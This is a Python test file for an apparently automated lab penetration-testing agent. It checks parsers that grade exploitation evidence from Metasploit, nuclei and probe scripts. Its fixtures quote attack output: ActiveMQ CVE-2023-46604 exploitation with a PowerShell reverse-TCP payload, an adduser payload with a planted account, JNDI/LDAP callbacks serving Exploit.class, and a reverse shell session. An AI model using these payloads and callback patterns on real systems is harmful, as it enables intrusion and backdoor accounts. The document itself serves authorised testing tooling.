def test_metasploit_delivery_without_session_is_l3_proof_pending_not_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = (
        "RHOSTS => 192.168.78.130\n"
        "RPORT => 61616\n"
        "PAYLOAD => cmd/windows/powershell_reverse_tcp\n"
        "[+] 192.168.78.130:61616 - The target appears to be vulnerable. Apache ActiveMQ 5.18.2\n"
        "[*] 192.168.78.130:61616 - Using URL: http://192.168.78.129:8080/abcd\n"
        "[*] 192.168.78.130:61616 - Sent ClassPathXmlApplicationContext configuration file.\n"
        "[*] Exploit completed, but no session was created.\n"
    )
    findings = parse_metasploit_exploit(text)

    assert any(item["type"] == "metasploit_payload_delivery" for item in findings)
    delivery = next(item for item in findings if item["type"] == "metasploit_payload_delivery")
    assert delivery["status"] == "delivered"
    assert delivery["service"] == "tcp:61616"
    assert delivery["target"] == "192.168.78.130"
    assert delivery["control_evidence"] is False

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_exploit",
            command=("msfconsole", "-x", "run"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.l3_validation is True
    assert state.summary.l4_control is False
    assert any("proof-pending" in item.lower() for item in state.summary.notes)
    assert any("small command proof" in item.lower() for item in state.next_actions)


def test_python_probe_no_callback_creates_generic_proof_loop_blocker() -> None:
    text = (
        "[+] HTTP server listening on 0.0.0.0:8000\n"
        "[+] Exploit packet sent\n"
        "Total requests received: 0\n"
        "No callbacks received\n"
    )
    findings = parse_tool_output("python_probe_runner", text, "")
    proof_loop = next(item for item in findings if item.get("type") == "proof_loop_observation")

    assert proof_loop["status"] == "blocked"
    assert proof_loop["stage_flags"]["listener_ready"] is True
    assert proof_loop["stage_flags"]["trigger_sent"] is True
    assert "no_payload_fetch_or_callback" in proof_loop["failure_reasons"]
    assert not any(item.get("type") == "target_command_result" for item in findings)


def test_python_probe_trigger_without_readback_guides_proof_verification() -> None:
    text = (
        "[+] HTTP server on port 8888\n"
        "[*] Connecting to 192.168.78.130:61616...\n"
        "[+] Connected\n"
        "[*] Sending exploit packet (113 bytes)...\n"
        "[*] Response (342 bytes): b'\\x00\\x00\\x01R\\x01ActiveMQ'\n"
        "[+] Exploit sent. Check for proof file via SMB or wait for callback.\n"
    )
    findings = parse_tool_output("python_probe_runner", text, "")
    proof_loop = next(item for item in findings if item.get("type") == "proof_loop_observation")

    assert proof_loop["status"] == "blocked"
    assert proof_loop["stage_flags"]["listener_ready"] is True
    assert proof_loop["stage_flags"]["trigger_sent"] is True
    assert "target_readback_missing" in proof_loop["failure_reasons"]
    assert any("proof marker" in item.lower() or "callback" in item.lower() for item in proof_loop["required_next_steps"])


def test_python_probe_payload_fetch_without_callback_guides_command_payload_repair() -> None:
    text = (
        "[+] HTTP server listening on 0.0.0.0:8000\n"
        "[+] Trigger sent\n"
        '192.168.78.130 - - [30/Jun/2026 05:02:01] "GET /exploit.xml HTTP/1.1" 200 -\n'
    )
    findings = parse_tool_output("python_probe_runner", text, "")
    proof_loop = next(item for item in findings if item.get("type") == "proof_loop_observation")

    assert proof_loop["status"] == "blocked"
    assert proof_loop["stage_flags"]["payload_fetch_seen"] is True
    assert "payload_fetch_without_command_callback" in proof_loop["failure_reasons"]
    assert any("command payload" in item.lower() for item in proof_loop["required_next_steps"])


def test_python_probe_input_sink_miss_guides_logged_input_enumeration() -> None:
    text = (
        "[+] LDAPRefServer listening on 0.0.0.0:1389\n"
        "[+] Trigger sent with query parameter\n"
        "No LDAP requests received\n"
    )
    findings = parse_tool_output("python_probe_runner", text, "")
    proof_loop = next(item for item in findings if item.get("type") == "proof_loop_observation")

    assert proof_loop["status"] == "blocked"
    assert proof_loop["stage_flags"]["listener_ready"] is True
    assert proof_loop["stage_flags"]["trigger_sent"] is True
    assert "input_sink_not_found" in proof_loop["failure_reasons"]
    assert any("headers" in item.lower() and "body" in item.lower() for item in proof_loop["required_next_steps"])


def test_python_probe_jndi_lookup_without_class_fetch_guides_helper_repair() -> None:
    text = (
        "LDAPRefServer listening on 0.0.0.0:1389\n"
        "Sending LDAP reference result for Exploit redirecting to http://192.168.78.129:8000/Exploit.class\n"
    )
    findings = parse_tool_output("python_probe_runner", text, "")
    proof_loop = next(item for item in findings if item.get("type") == "proof_loop_observation")

    assert proof_loop["status"] == "blocked"
    assert proof_loop["stage_flags"]["jndi_lookup_seen"] is True
    assert "jndi_lookup_without_payload_fetch" in proof_loop["failure_reasons"]
    assert any("class server" in item.lower() and "marshalsec" in item.lower() for item in proof_loop["required_next_steps"])


def test_python_probe_ldap_connection_is_lookup_not_command_callback() -> None:
    text = (
        "[+] LDAP server listening on 0.0.0.0:1389\n"
        "[+] LDAP connection from 192.168.78.130:49152\n"
        "[+] Sending LDAP reference result for Exploit redirecting to http://192.168.78.129:8000/#Exploit\n"
    )
    findings = parse_tool_output("python_probe_runner", text, "")
    proof_loop = next(item for item in findings if item.get("type") == "proof_loop_observation")

    assert proof_loop["status"] == "blocked"
    assert proof_loop["stage_flags"]["jndi_lookup_seen"] is True
    assert proof_loop["stage_flags"].get("proof_callback_seen") is not True
    assert "jndi_lookup_without_payload_fetch" in proof_loop["failure_reasons"]


def test_python_probe_class_fetch_is_payload_fetch_stage() -> None:
    text = (
        "[+] HTTP server listening on 0.0.0.0:8000\n"
        "[+] Trigger sent\n"
        '192.168.78.130 - - [01/Jul/2026 18:00:01] "GET /Exploit.class HTTP/1.1" 200 -\n'
    )
    findings = parse_tool_output("python_probe_runner", text, "")
    proof_loop = next(item for item in findings if item.get("type") == "proof_loop_observation")

    assert proof_loop["stage_flags"]["payload_fetch_seen"] is True
    assert "payload_fetch_without_command_callback" in proof_loop["failure_reasons"]


def test_python_probe_target_callback_sets_command_primitive_not_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = (
        "[+] Serving payload\n"
        "[+] Trigger sent\n"
        '192.168.78.130 - - [30/Jun/2026 05:02:02] "GET /poc.xml HTTP/1.1" 200 -\n'
        '192.168.78.130 - - [30/Jun/2026 05:02:03] "GET /l4-WIN-TARGET-01-SYSTEM HTTP/1.1" 404 -\n'
    )
    findings = parse_tool_output("python_probe_runner", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="python_probe_runner",
            command=("python3", "proof.py"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is False


def test_python_probe_listener_and_artifact_failures_are_local_proof_loop_failures() -> None:
    busy = parse_tool_output("python_probe_runner", "OSError: [Errno 98] Address already in use\n", "")
    missing = parse_tool_output("python_probe_runner", "python3: can't open file '/tmp/missing.py': No such file or directory\n", "")
    script = parse_tool_output("python_probe_runner", "Traceback (most recent call last):\n  File \"poc.py\", line 1\nSyntaxError: invalid syntax\n", "")

    assert "listener_port_busy" in next(item for item in busy if item.get("type") == "proof_loop_observation")["failure_reasons"]
    assert "local_artifact_path_error" in next(item for item in missing if item.get("type") == "proof_loop_observation")["failure_reasons"]
    assert "helper_script_error" in next(item for item in script if item.get("type") == "proof_loop_observation")["failure_reasons"]


def test_metasploit_adduser_exports_same_candidate_credential() -> None:
    text = (
        "RHOSTS => 192.168.78.130\n"
        "RPORT => 61616\n"
        "PAYLOAD => cmd/windows/adduser\n"
        "USER => netsec_admin\n"
        "PASS => Pwn3d!2026!\n"
        "[*] Sent ClassPathXmlApplicationContext configuration file.\n"
        "[*] Exploit completed, but no session was created.\n"
    )

    findings = parse_metasploit_exploit(text)
    candidate = next(item for item in findings if item.get("type") == "credential_candidate_result")

    assert candidate["candidates"][0]["username"] == "netsec_admin"
    assert candidate["candidates"][0]["password_ref"] == "Pwn3d!2026!"
    assert "PASS => <redacted>" in candidate["raw"]


def test_target_readable_http_proof_file_counts_as_l4_only_when_host_matches_target() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    stdout = "HTTP/1.1 200 OK\r\nServer: Microsoft-IIS/10.0\r\n\r\niis apppool\\defaultapppool\r\n"
    findings = parse_tool_output("curl_http_probe", stdout, "")
    findings = [
        dict(item, host="192.168.78.130", url="http://192.168.78.130/pwn.txt", path="/pwn.txt")
        for item in findings
    ]

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="curl_http_probe",
            command=("curl", "-i", "http://192.168.78.130/pwn.txt"),
            status="success",
            returncode=0,
            stdout=stdout,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=stdout,
            request_arguments={"url": "http://192.168.78.130/pwn.txt"},
        ),
    )

    assert state.summary.l4_control is True
    assert any("feedback-capable command evidence" in item.lower() for item in state.summary.notes)


def test_local_pwned_print_without_target_context_does_not_count_as_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    text = "PWNED\n"
    findings = parse_tool_output("kali_bash_exec", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_exec",
            command=("kali-bash", "exec", "default"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.l4_control is False


def test_kali_bash_http_proof_response_uses_command_url_context() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    payload = {
        "status": "success",
        "returncode": 0,
        "stdout": "HTTP/1.1 200 OK\r\nServer: Microsoft-IIS/10.0\r\n\r\nwin-target-01\r\n",
        "stderr": "",
        "session": {
            "session_id": "default",
            "cwd": "/tmp",
            "alive": True,
            "last_command": "curl -i http://192.168.78.130/pwn.txt",
        },
        "job": {},
    }
    stdout = __import__("json").dumps(payload)
    findings = parse_tool_output("kali_bash_exec", stdout, "")
    proof = next(item for item in findings if item.get("type") == "target_command_result")

    assert proof["host"] == "192.168.78.130"
    assert proof["path"] == "/pwn.txt"

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="kali_bash_exec",
            command=("kali-bash", "exec", "default"),
            status="success",
            returncode=0,
            stdout=stdout,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=payload["stdout"],
        ),
    )

    assert state.summary.l4_control is True


def test_metasploit_info_and_check_fixtures_are_structured() -> None:
    info_text = Path("tests/fixtures/metasploit_activemq_info.txt").read_text(encoding="utf-8")
    check_text = Path("tests/fixtures/metasploit_check_vulnerable.txt").read_text(encoding="utf-8")

    info = parse_metasploit_info(info_text)
    check = parse_metasploit_check(check_text)

    assert info[0]["module"] == "exploit/multi/misc/apache_activemq_rce_cve_2023_46604"
    assert info[0]["rank"] == "Excellent"
    assert info[0]["check_supported"] is True
    assert info[0]["cve"] == "CVE-2023-46604"
    assert info[0]["payload_catalog_status"] in {"available", "unavailable_or_empty"}
    assert check[0]["status"] == "vulnerable"
    assert check[0]["cve"] == "CVE-2023-46604"


def test_metasploit_log4shell_scanner_positive_is_structured() -> None:
    text = """
[+] 192.168.78.130:8080 - Log4Shell found via / (header: User-Agent)
[+] 192.168.78.130:8080 - Log4Shell found via / (header: X-Api-Version)
"""
    findings = attach_request_context(
        parse_tool_output("metasploit_module_run", text, ""),
        tool_id="metasploit_module_run",
        arguments={
            "module": "auxiliary/scanner/http/log4shell_scanner",
            "target": "192.168.78.130",
            "rport": 8080,
        },
    )

    assert findings[0]["type"] == "metasploit_check_result"
    assert findings[0]["status"] == "vulnerable"
    assert findings[0]["cve"] == "CVE-2021-44228"
    assert findings[0]["service"] == "tcp:8080"
    assert {"location": "header", "name": "User-Agent", "path": "/"} in findings[0]["input_sinks"]


def test_metasploit_info_parser_handles_wrapped_check_supported() -> None:
    info = parse_metasploit_info(
        """
       Name: Apache ActiveMQ Unauthenticated Remote Code Execution
     Module: exploit/multi/misc/apache_activemq_rce_cve_2023_46604
 Check supported:
       Yes
References:
  CVE: CVE-2023-46604
"""
    )

    assert info[0]["check_supported"] is True
    assert info[0]["module"] == "exploit/multi/misc/apache_activemq_rce_cve_2023_46604"


def test_web_validation_and_discovery_fixtures_are_structured() -> None:
    nuclei_text = Path("tests/fixtures/nuclei_activemq_jsonl.txt").read_text(encoding="utf-8")
    nikto_text = Path("tests/fixtures/nikto_iis_sample.txt").read_text(encoding="utf-8")
    ffuf_text = Path("tests/fixtures/ffuf_json_sample.json").read_text(encoding="utf-8")
    gobuster_text = Path("tests/fixtures/gobuster_sample.txt").read_text(encoding="utf-8")

    nuclei = parse_nuclei(nuclei_text)
    nikto = parse_nikto(nikto_text)
    ffuf = parse_ffuf(ffuf_text)
    gobuster = parse_gobuster(gobuster_text)

    assert any(item.get("cve") == "CVE-2023-46604" and item.get("severity") == "high" for item in nuclei)
    assert any(item.get("signal") == "Server:" for item in nikto)
    assert ffuf[0]["url"].endswith("/admin")
    assert ffuf[0]["status"] == 401
    assert gobuster[0]["path"] == "/admin"
    assert gobuster[0]["status"] == "401"


def test_observer_marks_hypothesis_validated_from_nuclei_cve() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="hyp-activemq",
            target="192.168.78.130",
            service="activemq",
            title="ActiveMQ RCE",
            cve="CVE-2023-46604",
            severity="high",
        )
    )
    nuclei_text = Path("tests/fixtures/nuclei_activemq_jsonl.txt").read_text(encoding="utf-8")
    findings = parse_nuclei(nuclei_text)

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="nuclei_safe_templates",
            command=("nuclei",),
            status="success",
            returncode=0,
            stdout=nuclei_text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=nuclei_text,
        ),
    )

    assert state.summary.l3_validation is True
    assert state.hypotheses[0].status == "validated"
    assert state.hypotheses[0].evidence


def test_observer_marks_hypothesis_validated_from_metasploit_check() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="hyp-activemq",
            target="192.168.78.130",
            service="activemq",
            title="ActiveMQ RCE",
            cve="CVE-2023-46604",
            severity="high",
        )
    )
    check_text = Path("tests/fixtures/metasploit_check_vulnerable.txt").read_text(encoding="utf-8")
    findings = parse_metasploit_check(check_text)

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_check",
            command=("msfconsole",),
            status="success",
            returncode=0,
            stdout=check_text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=check_text,
        ),
    )

    assert state.summary.l3_validation is True
    assert state.hypotheses[0].status == "validated"


def test_metasploit_cve_evidence_does_not_pollute_generic_http_hypothesis() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="validation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="http-service-80",
            target="192.168.78.130",
            service="http",
            title="Generic HTTP service",
            severity="unknown",
            status="hypothesis",
        )
    )
    text = "The target appears to be vulnerable. Apache ActiveMQ 5.18.2 CVE-2023-46604"
    findings = attach_request_context(
        parse_metasploit_check(text),
        tool_id="metasploit_check",
        arguments={
            "module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604",
            "target": "192.168.78.130",
            "rport": 61616,
        },
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_check",
            command=("msfconsole", "-x", "check"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    http_hypothesis = next(item for item in state.hypotheses if item.id == "http-service-80")
    assert http_hypothesis.status == "hypothesis"
    assert not http_hypothesis.evidence
    assert any(item.cve == "CVE-2023-46604" and item.service == "tcp:61616" for item in state.hypotheses)


def test_metasploit_module_run_parser_marks_opened_session() -> None:
    findings = parse_tool_output(
        "metasploit_module_run",
        "[*] Command shell session 7 opened (192.168.78.129:4444 -> 192.168.78.130:49158)\n",
        "",
    )

    assert findings[0]["type"] == "metasploit_session"
    assert findings[0]["status"] == "opened"


def test_candidate_table_includes_scores_ports_and_reasons() -> None:
    table = format_candidate_table(
        [
            TargetCandidate(
                host="192.168.78.130",
                open_ports=[80, 445, 61616],
                services=["http", "microsoft-ds", "apachemq"],
                score=90,
                reasons=["ActiveMQ OpenWire port 61616"],
            )
        ]
    )

    assert "Target Candidates" in table
    assert "192.168.78.130" in table
    assert "61616" in table
    assert "ActiveMQ OpenWire" in table
